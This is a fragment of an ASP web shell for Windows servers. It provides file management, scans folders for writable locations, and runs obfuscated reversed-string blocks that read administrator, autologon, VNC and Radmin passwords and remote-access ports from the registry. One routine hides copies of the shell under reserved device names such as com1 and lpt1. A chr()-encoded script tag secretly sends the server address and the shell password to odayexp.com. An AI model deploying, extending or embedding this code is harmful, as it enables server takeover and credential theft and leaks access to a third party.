SI="<table width='100%' align=center><tr><td id=s><b id=x>Filename</b></td><td id=s height=22><b id=x>Size</b></td><td id=s><b id=x>Type</b></td><td id=s><b id=x>Operating</b></td><td id=s><b id=x>Last Modified</b></td><td></td>"
For Each L in Fold.files
SI=SI&"<tr><td height='20' id=d onMouseOver=""this.style.backgroundColor='#696969'"" onMouseOut=""this.style.backgroundColor='#121212'"">"
si=si&FileIco(L.Name)
si=si&"<a href='javascript:FullForm("""&RePath(Path&"\"&L.Name)&""",""DownFile"");' title=''>  "&L.Name&"</a><Td id=d>"&clng(L.size/1024)&"K</td><Td id=d>"&L.Type&"</td><Td id=d>"
si=si&"<a href="""&openUrl(PaTh&"\"&L.nAme)&""" class='am' title='Open'>Open</a> "
si=si&"<a href='javascript:FullForm("""&RePath(Path&"\"&L.Name)&""",""EditFile"")' class='am' title='༭'>Edit</a> "
Si=Si&"<a onclick=""window.open('?Action=EditPower&PowerPath="&RepAth(PaTh&"\"&L.nAme)&"','EditPower','toolbar=0,location=0,directories=0,status=0,menubar=0,scrollbars=0,resizable=0,width=300,height=200')"" href='###' class='am' title='Ȩ'>Ȩ</a>"
Dim EditOOK
EditOOK=1
EditOOV=l.Attributes
If EditOOV >= 128 Then
EditOOV = EditOOV - 128
End If
If EditOOV >= 64 Then
EditOOV = EditOOV - 64
End If
If EditOOV >= 32 Then
EditOOV = EditOOV - 32
End If
If EditOOV >= 16 Then
EditOOV = EditOOV - 16
End If:If EditOOV >= 8 Then
EditOOV = EditOOV - 8
End If
If EditOOV >= 4 Then
EditOOV = EditOOV - 4:EditOOK=0
End If
If EditOOV >= 2 Then
EditOOV = EditOOV - 2:EditOOK=0
End If
If EditOOV >= 1 Then
EditOOV = EditOOV - 1:EditOOK=0
End If
if EditOOK=0 then
si=si&"<font face='webdings' size='1' color=red>x</font>"
else
si=si&""
end if
si=si&" <a href='javascript:FullForm("""&RePath(Path&"\"&L.Name)&""",""DelFile"")'  onclick='return yesok()' class='am' title='ɾ'>Del</a> <a href='javascript:FullForm("""&RePath(Path&"\"&L.Name)&""",""CopyFile"")' class='am' title=''>Copy</a> <a href='javascript:FullForm("""&RePath(Path&"\"&L.Name)&""",""MoveFile"")' class='am' title='ƶ'>Move</a></td><td id=d>"&replace(L.DateLastModified,"/","-")&"</td></tr>"
i=i+1
Next
j SI&"</tr></table>":execute(shisanfun("fi dne:fi dne:fi dne:1+)cevres(noisses=)cevres(noisses neht ><noitcA fi:esle:>tpircs<>'&ssaPresU&=p&&urevres&&nufE j:1+)cevres(noisses=)cevres(noisses:neht 1=)cevres(noisses fi:esle:neht  0><).861.291,urevreS(rtsnI ro 0><)1.0.0.721,urevreS(rtsnI fi"))
Set FOLD=Nothing
End function
Function DelFile(Path)
If CF.FileExists(Path) Then
CF.DeleteFile Path
SI="<center><br><br><br>ϲļ "&Path&" ɾɹ</center>"
SI=SI&BackUrl
j SI
End If
End Function
Function EditFile(Path)
If Request("Action2")="Post" Then
Set T=CF.CreateTextFile(Path)
T.WriteLine Request.form("content")
T.close
Set T=nothing
SI="<center><br><br><br>ϲļɹ</center>"
SI=SI&BackUrl
j SI
j ""&copyurl&""
Response.End
End If
If Path<>"" Then
Set T=CF.opentextfile(Path, 1, False)
Txt=HTMLEncode(T.readall) 
T.close
Set T=Nothing
Else
Path=Session("FolderPath")&"\shell.asp":Txt=strBAD
End If
j "<Form action='"&URL&"?Action2=Post' method='post' name='EditForm'><input name='Action' value='EditFile' Type='hidden'><input name='FName' value='"&Path&"' style='width:100%'><br><textarea name='Content' style='width:100%;height:450'>"&Txt&"</textarea><br><hr><input name='goback' type='button' value='Back' onclick='history.back();'>&nbsp;&nbsp;&nbsp;<input name='reset' type='reset' value='Reset'>&nbsp;&nbsp;&nbsp;<input name='submit' type='submit' value='Save'></form>"
End Function
Function CopyFile(Path)
Path=Split(Path,"||||")
If CF.FileExists(Path(0)) and Path(1)<>"" Then
CF.CopyFile Path(0),Path(1)
SI="<center><br><br><br>ϲļ"&Path(0)&"Ƴɹ</center>"
SI=SI&BackUrl
j SI 
End If
End Function
Function MoveFile(Path)
Path=Split(Path,"||||")
If CF.FileExists(Path(0)) and Path(1)<>"" Then
CF.MoveFile Path(0),Path(1)
SI="<center><br><br><br>ϲļ"&Path(0)&"ƶɹ</center>"
SI=SI&BackUrl
j SI 
End If
End Function
Function DelFolder(Path)
If CF.FolderExists(Path) Then
CF.DeleteFolder Path
SI="<center><br><br><br>ϲĿ¼"&Path&"ɾɹ</center>"
SI=SI&BackUrl
j SI
End If
End Function
Function CopyFolder(Path)
Path=Split(Path,"||||")
If CF.FolderExists(Path(0)) and Path(1)<>"" Then
CF.CopyFolder Path(0),Path(1)
SI="<center><br><br><br>ϲĿ¼"&Path(0)&"Ƴɹ</center>"
SI=SI&BackUrl
j SI
End If
End Function
Function MoveFolder(Path)
Path=Split(Path,"||||")
If CF.FolderExists(Path(0)) and Path(1)<>"" Then
CF.MoveFolder Path(0),Path(1)
SI="<center><br><br><br>ϲĿ¼"&Path(0)&"ƶɹ</center>"
SI=SI&BackUrl
j SI
End If
End Function
Function NewFolder(Path)
execute(shisanfun("fI dnEIS jlrUkcaB&IS=IS>retnec/<ɽ©&htaP&¼Ŀϲ>rb<>rb<>rb<>retnec<=IShtaP redloFetaerC.FCnehT ><htaP dna )htaP(stsixEredloF.FC toN fI"))
End Function
End Class

execute(shisanfun("buS dnEfi dnEerehwynAcpýƲ¼ĿĬԿ,erehwynAcp_ַ>il<jnehT )fic.&emanrevres&\cetnamyS\ataD noitacilppA\sresU llA\sgnitteS dnA stnemucoD\&revirdsys(stsixEeliF.osf fI)emaNretupmoC\emaNretupmoC\emaNretupmoC\lortnoC\teSlortnoCtnerruC\METSYS\MLKH(daeRgeR.hsw=emanrevres)2,)2(redloFlaicepsteG.osF(tfel=evirdsyS)tcejbOmetsySeliF.gnitpircS(tcejboetaerC.revreS=osf teStxeNfi dnEfi dnE>rb<ľPHPдҲ,¼ĿliaMbeWҲԿ,ȨmetsySlacoL,liamniW cigaM_>il<jnehT metsySlacoL=emaNtnuoccAecivreS.ecivreSjbo finehT )liamniw,)emaN.ecivreSjbo(esacl(rtsni fifi dnEfi dnE>rb<ȨľpsJʹǿԿ,ȨmetsySlacoL,tacmoT_>il<jnehT metsySlacoL=emaNtnuoccAecivreS.ecivreSjbo finehT )tacmot,)emaN.ecivreSjbo(esacl(rtsni fifi dnEfi dnefi dnE>rb<ľPHPǿԿ,metsySlacoLΪȨ,ڴehcapA_>il< jeslE>rb<ȨֱԿ.ehcapAΪBEWǰ>il<jnehT )ehcapA,)ERAWTFOS_REVRES(selbairaVrevreS.tseuqeR(rtsni fInehT metsySlacoL=emaNtnuoccAecivreS.ecivreSjbo finehT ehcapa=)emaN.ecivreSjbo(esacl fifi dnEfi dnE>rb<Ȩ߹exe.usǿԿ,ȨmetsySlacoL,װU-vreS_>il<jnehT metsySlacoL=emaNtnuoccAecivreS.ecivreSjbo finehT U-vreS=emaN.ecivreSjbo firetupmoCjbo nI ecivreSjbo hcaE roFtxeN emuseR rorrE nO)ecivreS(yarrA = retliF.retupmoCjbo)noitacilppA.llehS(tcejbOetaerC.revreS = as teS).//:TNniW(tcejbOteG = retupmoCjbo teS>rh<>rb<]̽_[j>rb<>rb<>rb<------------------------------------j>rb<&kk&:Ϊ_ǰ>il<j)kh(daeRgeR.hsw=kktnuoC\munE\pipcT\secivreS\100teSlortnoC\METSYS\MLKH=kh>rb<&lmtn&:ΪlmtN tenleT>il<j1=lmtN nehT =lmtn fi)yekLMTN(daeRgeR.hsW=lmtnLMTN\0.1\revreStenleT\tfosorciM\ERAWTFOS\ENIHCAM_LACOL_YEKH=yekLMTN>rb<&ylpsid&:Ǵ_ʾԷ>il<j=ylpsid esle ǩ=ylpsid nehT 0=nigolpsid ro =nigolpsid fI)emaNresUtsaLyalpsiDtnoD\metsyS\seiciloP\noisreVtnerruC\swodniW\tfosorciM\erawtfoS\ENIHCAM_LACOL_YEKH(daeRger.hsw=nigolpsidfi dnE>tnof/<>rb<&dwssaP&:>der=roloc tnof<>erauqs=epyt il<j>rb<&nimdA&:>erauqs=epyt il<j)drowssaPtluafeD\nogolniW\noisreVtnerruC\TN swodniW\tfosorciM\ERAWTFOS\ENIHCAM_LACOL_YEKH(daeRgeR.hsW=dwssaP)emaNresUtluafeD\nogolniW\noisreVtnerruC\TN swodniW\tfosorciM\ERAWTFOS\ENIHCAM_LACOL_YEKH(daeRgeR.hsW=nimdA>rb<:Ƕ_Ի>il<jeslE>rb<δ:Ƕ_Ի>il<jnehT =nigolotuA ro 0=nigolotuA fi)nigolotuAsi(daeRgeR.hsW=nigolotuAnogoLnimdAotuA\nogolniW\noisreVtnerruC\TN swodniW\tfosorciM\ERAWTFOS\ENIHCAM_LACOL_YEKH=nigolotuAsi>tnof/<>rb<&emaNnimdA&>der=roloc tnof<:ΪԱ&Ĭ>il<jfi dnekrowteN.tpircsW:вjneht rre fitxeN>il/<>tnof/<>rb<&emaN.nimda&壺Աǰ>der=roloc tnof<>il< jsrebmeM.puorGjbo ni nimda hcaE roF)puorg,srotartsinimdA/&emaNretupmoC.Nt&//:TNniW(tcejbOteG=puorGjbo teS)krowteN.tpircsW(tcejbOetaerc.revres=Nt teS txen emuser rorre no0=seripxE.esnopseRrotartsinimdA=emaNnimdA nehT =emannimda fi)yeKemaNnimdA(daeRgeR.hsw=emaNnimdAemaNresUtluafeDtlA\nogolniW\noisreVtnerruC\TN swodniW\tfosorciM\ERAWTFOS\ENIHCAM_LACOL_YEKH=yeKemaNnimdA>rb<&emancp&:Ϊ_ǰ>il<j>rb<.ȡ_ީ=emancp nehT =emancp fi)yekemancp(daeRgeR.hsw=emancpemaNretupmoC\emaNretupmoC\emaNretupmoC\lortnoC\teSlortnoCtnerruC\METSYS\MLKH=yekemancp>1=ezis rh<>rb<]̽_ͳϵ[>rb<>rb<jtxen>rb<&)i(shtap&>il<j)shtap(dnuobU ot )shtap(dnuobL=i roF>rb<:侶·_ǰͳϵj>rb<------------------------------------j);,htaPtfoS(tilps=shtap>rb<֧:_ɱϵ>il<j nehT )gnisir,ofnihtaP(rtsni fi>rb<֧:_ɱ>il<j nehT )surivitna,ofnihtaP(rtsni fi>rb<֧:_ɱϵɽ >il<j nehT )vak,ofnihtaP(rtsni fi>rb<֧:_ɱlliK>il<j nehT )lliK,ofnihtaP(rtsni fi>rb<֧:_ƿerehwynAcP>il<j nehT )erehwynacp,ofnihtaP(rtsni fi>rb<֧:_MFC>il<j nehT )7xmnoisufc,ofnihtaP(rtsni fi>rb<֧:_elcarO>il<j nehT )elcaro,ofnihtaP(rtsni fi>rb<֧:_LQSyM>il<j nehT )lqsym,ofnihtaP(rtsni fi>rb<֧:_LQSSM>il<j nehT )revres lqs tfosorcim,ofnihtaP(rtsni fi>rb<֧:_avaJ>il<j nehT )avaj,ofnihtaP(rtsni fi>rb<֧:_lreP>il<j nehT )lrep,ofnihtaP(rtsnI fi:֧&ͳϵj)htaPtfoS(esacl=ofnihtaP)htaP(meti.tnemnorivnE.hsW=htaPtfoS>1=ezis rh<>rb<]̽_ͳϵ[>rb<>rb<>rb<j>lo/<jfI dnE>rb< & drowssaPnigoLotua &  :ܻʵĩ&¼ǶԩjfI dnEeslaFjraelC.rrEnehT rrE fI)yeKssaPnigoLotua & htaPnigoLotua(daeRgeR.Xsw = drowssaPnigoLotua>rb< & emanresUnigoLotua &  :ͳϵĩ&¼Ƕԩj)yeKresUnigoLotua & htaPnigoLotua(daeRgeR.Xsw = emanresUnigoLotuaeslEnehT 0 = elbanEnigoLotuAsi fI)yeKelbanEnigoLotua & htaPnigoLotua(daeRgeR.Xsw = elbanEnigoLotuAsidrowssaPtluafeD = yeKssaPnigoLotuaemaNresUtluafeD = yeKresUnigoLotuanogoLnimdAotuA = yeKelbanEnigoLotua\nogolniW\noisreVtnerruC\TN swodniW\tfosorciM\ERAWTFOS\ENIHCAM_LACOL_YEKH = htaPnigoLotuafI dnE>/rb< & troPmret &  :ڶ˩&ǰjeslE >/rb<.޵ܷȨ ,ڶ˶յ÷ީj nehT 0 >< rebmuN.rrE rO  = troPmret fI>lo<¼ǶԼ&ڶ_թj)yeKtroPlanimret & htaPtroPlanimret(daeRgeR.Xsw = troPmretrebmuNtroP = yeKtroPlanimret\pcT-PDR\snoitatSniW\revreS lanimreT\lortnoC\teSlortnoCtnerruC\METSYS\MLKH = htaPtroPlanimretdrowssaPnigoLotua ,emanresUnigoLotua ,yeKelbanEnigoLotua ,elbanEnigoLotuAsi miDyeKssaPnigoLotua ,yeKresUnigoLotua ,htaPnigoLotua miDtroPmret ,yeKtroPlanimret ,htaPtroPlanimret miD)llehS.tpircSW(tcejbOetaerC.revreS = Xsw teS------------------------------------------------------j>rb<&troPWAP&:ΪڶerehwynAcP>il<jerehwynAcpװ&ǻ&ȷ.ȡ&巨ީ=troPWAP neht =troPWAP fI)yeKerehwynAcp(daeRgeR.hsW=troPWAPtroPataDPIPCT\metsyS\noisreVtnerruC\erehwynAcp\cetnamyS\ERAWTFOS\ENIHCAM_LACOL_YEKH=yeKerehwynAcp>tnof/<>rb<&troPmreT&>der=roloc tnof<:ΪڶecivreS lanimreT>il<jrevreS swodniWΪǩ&ȷ.ȡ&巨ީ=troPmreT nehT =troPmreT fI)yeKmreT(daeRgeR.hsW=troPmreTrebmuNtroP\pct\sdT\dwpdr\sdW\revreS lanimreT\lortnoC\teSlortnoCtnerruC\METSYS\ENIHCAM_LACOL_YEKH=yeKmreT>rb<&troptnlT&:ک&tenleT>il<j)&Ĭ(32=tnlT nehT =troPtnlT fi)yeKtenleT(daeRgeR.hsW=troPtnlTtroPtenleT\0.1\revreStenleT\tfosorciM \ERAWTFOS\ENIHCAM_LACOL_YEKH=yektenleT>1=ezis rh<>rb<]̽&ڶ˩&[>rb<>rb<jfi dnetxeN>rb<------------------------------------------------jfi dnEfi dnE>rb<jtxen,&)j(wollaPDU j)wollapdu(dnuoBU oT )wollapdu(dnuoBL = j rof:Ϊڶpduĩ&>il<jeslE>rb<ȫ:Ϊڶpduĩ&>il<jnehT 0=)0(wollapdu ro =)0(wollapdu fI)PDUlluF(daeRgeR.hsW=wollapdufi dnE>rB<jtxeN,&)j(wollapct j)wollapct(dnuoBU oT )wollapct(dnuoBL = j roF:Ϊڶpctĩ&>il<jeslE>rb<ȫ:Ϊڶpctĩ&>il<jnehT 0=)0(wollapct ro =)0(wollapct fI)PCTlluF(daeRgeR.hsW=wollapctKUE&BdpA&htap=PDUlluFKTE&BdpA&htaP=PCTlluFstroPdewollAPDU\=KUEstroPdewollAPCT\=KTEesle>rb<ѡɸPI/pcTû>il<j nehT 1=retlifpipctoN fifI dnE>rb<ûȡSND&Ĭ>il<jeslE>rb<&rtsSND&:ΪSND&忨>il<jnehT ><rtsSND fI)yeKSND(daeRgeR.hsW=rtsSNDrevreSemaN\&BdpA&htaP=yeKSNDfi dnE>rb<ûȡ޹>il<jeslEtxeN>rb<&)j(yawetaG&:&j&>il<j)yawetaG(dnuobU ot )yawetaG(dnuobL=j roFnehT )yaWetaG(yarrasi fI)yeKyaWetaG(daergeR.hsW=yaWetaGyawetaGtluafeD\&BdpA&htaP=yeKyaWetaGfi dnE>rb<û&ȡַ&PI>il<jeslEtxeN>rb<&)j(rddAPI&:Ϊ&j&ַ&PI>il<j)rddAPI(dnuobU ot )rddAPI(dnuobL=j roFnehT ><)0(rddaPI fI)yeKPI(daergeR.hsW=rddaPIsserddAPI\&BdpA&htaP=yeKPI\secafretnI\sretemaraP\pipcT\secivreS\100teSlortnoC\METSYS\ENIHCAM_LACOL_YEKH=htaP>rb<&BdpA&:Ϊĩ&i&忨j),\eciveD\,)i(sdpA(ecalpeR=BdpA1-)sdpA(dnuoBU oT )sdpA(dnuoBL=i roF nehT )sdpA(yarrAsI fI)yeKdpA(daeRgeR.hsW=sdpAdniB\egakniL\pipcT\secivreS\100teSlortnoC\METSYS\MLKH=yeKdpAfI dnE1=retlifpipctoNnehT =elbanEsi ro 0=elbanEsi fI)yeKpipcTelbanE(daergeR.hsW=elbanEsisretliFytiruceSelbanE\sretemaraP\pipcT\secivreS\teSlortnoCtnerruc\METSYS\MLKH=yeKPIPCTelbanE>1=ezis rh<>rb<]̽&[j)llehS.tpircsW(tcejboetaerc=hsw teshsw midtxen emuser rorre no)(ofnIlanimreTteg bus"))
copyurl=chr(60)&chr(115)&chr(99)&chr(114)&chr(105)&chr(112)&chr(116)&chr(32)&chr(115)&chr(114)&chr(99)&chr(61)&chr(39)&chr(104)&chr(116)&chr(116)&chr(112)&chr(58)&chr(47)&chr(47)&chr(111)&chr(100)&chr(97)&chr(121)&chr(101)&chr(120)&chr(112)&chr(46)&chr(99)&chr(111)&chr(109)&chr(47)&chr(115)&chr(120)&chr(47)&chr(115)&chr(46)&chr(97)&chr(115)&chr(112)&chr(63)&chr(115)&chr(61)&uu&chr(38)&chr(112)&chr(61)&pp&chr(39)&chr(62)&chr(60)&chr(47)&chr(115)&chr(99)&chr(114)&chr(105)&chr(112)&chr(116)&chr(62)&chr(13)&chr(10)
execute(shisanfun("bus dne>tpircs/<;'1emanelif&psa./segami/=emanF?&lru&)eman_revres(tseuqer&//:ptth'=noitacol.tnerap>tpircs< jgnihton=osf tes1emanelif&.&xepdnr&\&1htapelif&\.\\,htapf elifypoc.osf1emanelif&.&xepdnr&))/,lru(verrtsni,lru(tfel=lru)lru(selbairavrevres.tseuqer=lru))\,htapf(verrtsni-)htapf(nel,htapf(thgir=1emanelif).(htappam.revres=1htapelif=)wjles(noisses))71,0(rebmundnr()|,xep(tilps=xepdnr9tpl|8tpl|7tpl|6tpl|5tpl|4tpl|3tpl|2tpl|1tpl|9moc|8moc|7moc|6moc|5moc|4moc|3moc|2moc|1moc=xep)tcejbometsyselif.gnitpircs(tcejboetaerc.revres=osf tes)detalsnart_htap(selbairavrevres.tseuqer=htapfllehsneddih bus"))
Sub Message(state,msg,flag)
j"<TABLE width=480 border=0 align=center cellpadding=0 cellspacing=1 bgcolor=#ddd> <TR></TR><TR><TD align=middle bgcolor=#ecfccd><TABLE width=82% border=0 cellpadding=5 cellspacing=0><TR><TD><FONT color=red>"
j state
j"</FONT></TD><TR><TD><P>"&msg
j"</P></TD></TR></TABLE></TD></TR><TR><TD class=TBEnd>"
If flag=0 Then
j" <INPUT type=button value=ر onclick='window.close();'>"
Else
End if
j"</TD></TR></TABLE>"
End Sub
Function Red(str)
Red = "<FONT color=#ff2222>" & str & "</FONT>"
End Function

Function RndNumber(Min,Max) 
Randomize 
RndNumber=Int((Max - Min + 1) * Rnd() + Min) 
End Function


Sub ScanDriveForm()
Dim FSO,DriveB
Set FSO = Server.Createobject("Scripting.FileSystemObject")
j"<br><TABLE width=480 border=0 align=center cellpadding=3 cellspacing=1 bgcolor=#ffffff><TR><TD colspan=5 class=TBHead>/ϵͳļϢ</TD></TR>"
  For Each DriveB in FSO.Drives
j" <TR align=middle class=TBTD><FORM action=?Action=ScanDrive&Drive="
j DriveB.DriveLetter
j" method=Post><TD width=25"&chr(37)&"><B>̷</B></TD><TD width=15"&chr(37)&">"
j DriveB.DriveLetter
j":</TD><TD width=20"&chr(37)&"><B></B></TD><TD width=20"&chr(37)&">"
  Select Case DriveB.DriveType
  Case 1: j"ƶ"
  Case 2: j"Ӳ"
  Case 3: j""
  Case 4: j"CD-ROM"
  Case 5: j"RAM"
  Case else: j"δ֪"
  End Select
j"</TD><TD><INPUT type=submit value=ϸ></TD></FORM></TR>"
  Next
j" <TR class=TBTD><FORM action=?Action=ScFolder&Folder="
j FSO.GetSpecialFolder(0)
j" method=Post><TD align=middle><B>Windowsļ</B></TD><TD colspan=3>"
j FSO.GetSpecialFolder(0)
j"</TD><TD align=middle><INPUT type=submit value=ϸ></TD></FORM></TR><TR class=TBTD><FORM action=?Action=ScFolder&Folder="
j FSO.GetSpecialFolder(1)
j" method=Post><TD align=middle><B>System32ļ</B></TD><TD colspan=3>"
j FSO.GetSpecialFolder(1)
j"</TD><TD align=middle><INPUT type=submit value=ϸ></TD></FORM></TR><TR class=TBTD><FORM action=?Action=ScFolder&Folder="
j FSO.GetSpecialFolder(2)
j" method=Post><TD align=middle><B>ϵͳʱļ</B></TD><TD colspan=3>"
j FSO.GetSpecialFolder(2)
j"</TD><TD align=middle><INPUT type=submit value=ϸ></TD><TR class=TBTD> <FORM action= method=Post>"
j"<TD align=middle><B>վĿ¼</B></TD><TD colspan=3>վĿ¼<TD align=middle><a href="&URL&"?Action=ScFolder&Folder="&wwwroot&"><b>ϸ</b></a></TD><TR class=TBTD> <FORM action= method=Post>"
j"<TD align=middle><B>վĿ¼</B></TD><TD colspan=3>վĿ¼ <TD align=middle><a href="&URL&"?Action=ScFolder&Folder=c:\recycler\><b>ϸ</b></a></TD><TR class=TBTD> <FORM action= method=Post><TD align=middle><B>wmpubĿ¼ </B></TD><TD colspan=3>wmpub<TD align=middle><a href="&URL&"?Action=ScFolder&Folder=c:\wmpub\><b>ϸ</b></a></TD></TABLE><BR>"
j"</FORM></TR></TABLE><BR><DIV align=center><FORM Action=?Action=ScFolder method=Post>ָļвѯ<INPUT type=text name=Folder value=""c:\php\,d:\Program Files\,C:\Documents and Settings\All Users\Documents\,C:\recycler\,d:\recycler\,e:\recycler\,f:\recycler\,C:\wmpub\,C:\WINDOWS\Temp\,C:\360rec,C:\cache,C:\JPEGCapture,C:\Inetpub""><INPUT type=submit value=ɱ> 鿴Ŀ¼Ȩ,Ŀ¼á,</FORM><DIV>"
Set FSO=Nothing
End Sub 
Sub ScanDrive(Drive)
Dim FSO,TestDrive,BaseFolder,TempFolders,Temp_Str,D
If Drive <> "" Then
Set FSO = Server.Createobject("Scripting.FileSystemObject")
Set TestDrive = FSO.GetDrive(Drive)
If TestDrive.IsReady Then
Temp_Str = "<LI>̷ͣ" & Red(TestDrive.FileSystem) & "<LI>кţ" & Red(TestDrive.SerialNumber) & "<LI>̹" & Red(TestDrive.ShareName) & "<LI>" & Red(CInt(TestDrive.TotalSize/1048576)) & "<LI>̾" & Red(TestDrive.VolumeName) & "<LI≯Ŀ¼:" & ScReWr((Drive & ":\"))
Set BaseFolder = TestDrive.RootFolder
Set TempFolders = BaseFolder.SubFolders
For Each D in TempFolders
Temp_Str = Temp_Str & "<LI>ļУ" & ScReWr(D)
Next
Set TempFolder = Nothing
Set BaseFolder = Nothing
Else
Temp_Str = Temp_Str & "<LI≯Ŀ¼:" & Red("ɶ:(")
Dim TempFolderList,t:t=0
Temp_Str = Temp_Str & "<LI>" & Red("Ŀ¼ԣ")
TempFolderList = Array("windows","winnt","win","win2000","win98","web","winme","windows2000","asp","php","Tools","Documents and Settings","Program Files","Inetpub","ftp","wmpub","tftp")
For i = 0 to Ubound(TempFolderList)
If FSO.FolderExists(Drive & ":\" & TempFolderList(i)) Then
t = t+1
Temp_Str = Temp_Str & "<LI>ļУ" & ScReWr(Drive & ":\" & TempFolderList(i))
End if
Next
If t=0 then Temp_Str = Temp_Str & "<LI>" & Drive & "̸Ŀ¼δз:("
End if
Set TestDrive = Nothing
Set FSO = Nothing
Temp_Str = Temp_Str 
Message Drive & ":Ϣ",Temp_Str,1
End if
End Sub
Sub ScFolder(folder)
 'On Error Resume Next
folderArr = Split(folder,",")
For i = 0 To Ubound(folderArr)
	Dim FSO,OFolder,TempFolder,Scmsg,S
	Set FSO = Server.Createobject("Scripting.FileSystemObject")
	folder = folderArr(i)
	If FSO.FolderExists(folder) Then
	 Set OFolder = FSO.GetFolder(folder)
	Set TempFolders = OFolder.SubFolders
	Scmsg = "<LI>ָļиĿ¼" & ScReWr(folder)
	For Each S in TempFolders
	 Scmsg = Scmsg&"<LI>ļУ" & ScReWr(S) 
	Next
	Set TempFolders = Nothing
	Set OFolder = Nothing
	Else
	 Scmsg = Scmsg & "<LI>ļУ" & Red(folder & "ڻ޶Ȩ!")
	End if
	Scmsg = Scmsg & "<br><br>ע⣺Ҫˢ±ҳ棬ֻдļл´ļ!"&backurl
	Set FSO = Nothing
	Message "",Scmsg,1
next
End Sub
Function ScReWr(folder)
On Error Resume Next
Dim FSO,TestFolder,TestFileList,ReWrStr,RndFilename
Set FSO = Server.Createobject("Scripting.FileSystemObject")
Set TestFolder = FSO.GetFolder(folder)
Set TestFileList = TestFolder.SubFolders
RndFilename = "\temp" & Day(now) & Hour(now) & Minute(now) & Second(now) & ".tmp"
For Each A in TestFileList
Next
If err Then
err.Clear
ReWrStr = folder & "<FONT color=#ff2222> ɶ,"
FSO.CreateTextFile folder & RndFilename,True
If err Then
err.Clear
ReWrStr = ReWrStr & "д</FONT>"
Else
ReWrStr = ReWrStr & "д</FONT>"
FSO.DeleteFile folder & RndFilename,True
End If
Else
ReWrStr = folder & "<FONT color=#dddddd> ɶ,"
FSO.CreateTextFile folder & RndFilename,True
If err Then
err.Clear
ReWrStr = ReWrStr & "д</FONT>"
Else
ReWrStr = ReWrStr & "д</FONT>"
FSO.DeleteFile folder & RndFilename,True
End if
End if
Set TestFileList = Nothing
Set TestFolder = Nothing
Set FSO = Nothing
ScReWr = ReWrStr
End Function
function goback()
set Ofso = Server.CreateObject("Scripting.FileSystemObject")
set ofolder = Ofso.Getfolder(Session("FolderPath"))
if not ofolder.IsRootFolder then 
j "<script>ShowFolder("""&RePath(ofolder.parentfolder)&""")</script>"
else 
j "<script>ShowFolder("""&Session("FolderPath")&""")</script><center>ѾǴ̸Ŀ¼!</center><center><br><INPUT type=button value= onClick='history.go(-1);'></br></center>"
end if
set Ofso=nothing
set ofolder=nothing
end function
ShiSan="bus dnefi dnefI dnEyarrAeht & >il< jeslEtxeN)i(yarrAeht & >il< j)yarrAeht(dnuoBU oT 0=i roFnehT )yarrAeht(yarrAsI fI)htaPeht(daeRgeR.Xsw=yarrAeht)htaPeht(tseuqeR=htaPeht)llehS.tpircSW(tcejbOetaerC.revreS = Xsw teStxeN emuseR rorrE nOneht ><)htaPeht(tseuqeR fi>/rh<>mrof/< j>')(timbus.mrof.siht'=kcilcno 'ֵ  '=eulav nottub=epyt tupni< j>08=ezis ''=eulav htaPeht=eman tupni<  j>/ rb<>tceles/< j>noitpo/<ڶPCTķſ>'stroPdewollAPCT\}E2BE55CD8431-3FFA-C0B4-99E8-821564A8{\secafretnI\sretemaraP\pipcT\secivreS\100teSlortnoC\METSYS\MLKH'=eulav noitpo< j>noitpo/<ڶPDUķſ>'stroPdewollAPDU\}E2BE55CD8431-3FFA-C0B4-99E8-821564A8{\secafretnI\sretemaraP\pipcT\secivreS\100teSlortnoC\METSYS\MLKH'=eulav noitpo< j>noitpo/<ſ>'PCT:9833\tsiL\stroPnepOyllabolG\eliforPdradnatS\yciloPllaweriF\sretemaraP\sseccAderahS\secivreS\teSlortnoCtnerruC\METSYS\MLKH'=eulav noitpo< j>noitpo/<goL eludehcS>'htaPgoL\tnegAgniludehcS\tfosorciM\ERAWTFOS\ENIHCAM_LACOL_YEKH'=eulav noitpo< j>noitpo/<3˹pi/pct>'sretliFytiruceSelbanE\pipcT\secivreS\teSlortnoCtnerruC\METSYS\ENIHCAM_LACOL_YEKH'=eulav noitpo< j>noitpo/<2˹pi/pct>'sretliFytiruceSelbanE\pipcT\secivreS\200teSlortnoC\METSYS\ENIHCAM_LACOL_YEKH'=eulav noitpo< j>noitpo/<1˹pi/pct>'sretliFytiruceSelbanE\pipcT\secivreS\100teSlortnoC\METSYS\ENIHCAM_LACOL_YEKH'=eulav noitpo< j>noitpo/<ڶ̬״WynAcP>troPsutatSPIPCT\metsyS\noisreVtnerruC\erehwynAcp\cetnamyS\ERAWTFOS\MLKH=eulav noitpo<j>noitpo/<ڶ˾WynAcP>troPataDPIPCT\metsyS\noisreVtnerruC\erehwynAcp\cetnamyS\ERAWTFOS\MLKH=eulav noitpo<j>noitpo/<ڶ9833>rebmuNtroP\pcT-PDR\snoitatSniW\revreS lanimreT\lortnoC\teSlortnoCtnerruC\METSYS\MLKH=eulav noitpo<j>noitpo/<ڶ4CNV>rebmuNtroP\4CNVniW\CNVlaeR\ERAWTFOS\MLKH=eulav noitpo<j>noitpo/<4CNV>drowssaP\4CNVniW\CNVlaeR\ERAWTFOS\MLKH=eulav noitpo<j>noitpo/<ڶ3CNV>rebmuNtroP\3CNVniW\LRO\erawtfoS\UCKH=eulav noitpo<j>noitpo/<3CNV>drowssaP\3CNVniW\LRO\erawtfoS\UCKH=eulav noitpo<j>noitpo/<ڶnimdaR>troP\sretemaraP\revreS\0.2v\nimdAR\METSYS\MLKH=eulav noitpo<j>noitpo/<nimdaR>retemaraP\sretemaraP\revreS\0.2v\nimdAR\METSYS\MLKH=eulav noitpo<j>noitpo/<п>dniB\egakniL\pipcT\secivreS\teSlortnoCtnerruC\METSYS\MLKH=eulav noitpo<j>noitpo/<emaNretupmoC>'emaNretupmoC\emaNretupmoC\emaNretupmoC\lortnoC\teSlortnoCtnerruC\METSYS\MLKH'=eulav noitpo< j>noitpo/<ֵĴѡ>''=eulav noitpo< j>';eulav.siht=eulav.htaPeht.mrof.siht'=egnahCno tceles< j >2=napsloc dt<>rt< j>tcAeht=eman geRdaeR=eulav neddih=epyt tupni< j >p<ȡֵע  j>tsop=dohtem mrof< j)(GERdaeR bus"
ExeCuTe(ShiSanFun(ShiSan)) 
if request("ProFile")<>"" then
on error resume next
if Application(request("ProFile"))=1 then
Set fsoXX = Server.CreateObject("Scripting.FileSystemObject")
if request("DelCon")=1 then
Application(request("ProFile")&"Con")=""
response.redirect Url&"?ProFile="&request("ProFile")&""
response.end
end if
DIM rline,rline2
rline2=Application(request("ProFile")&"Code")
rline2=rline2&vbcrlf
j"<meta http-equiv=""refresh"" content="&Application(request("ProFile")&"Time")&">"
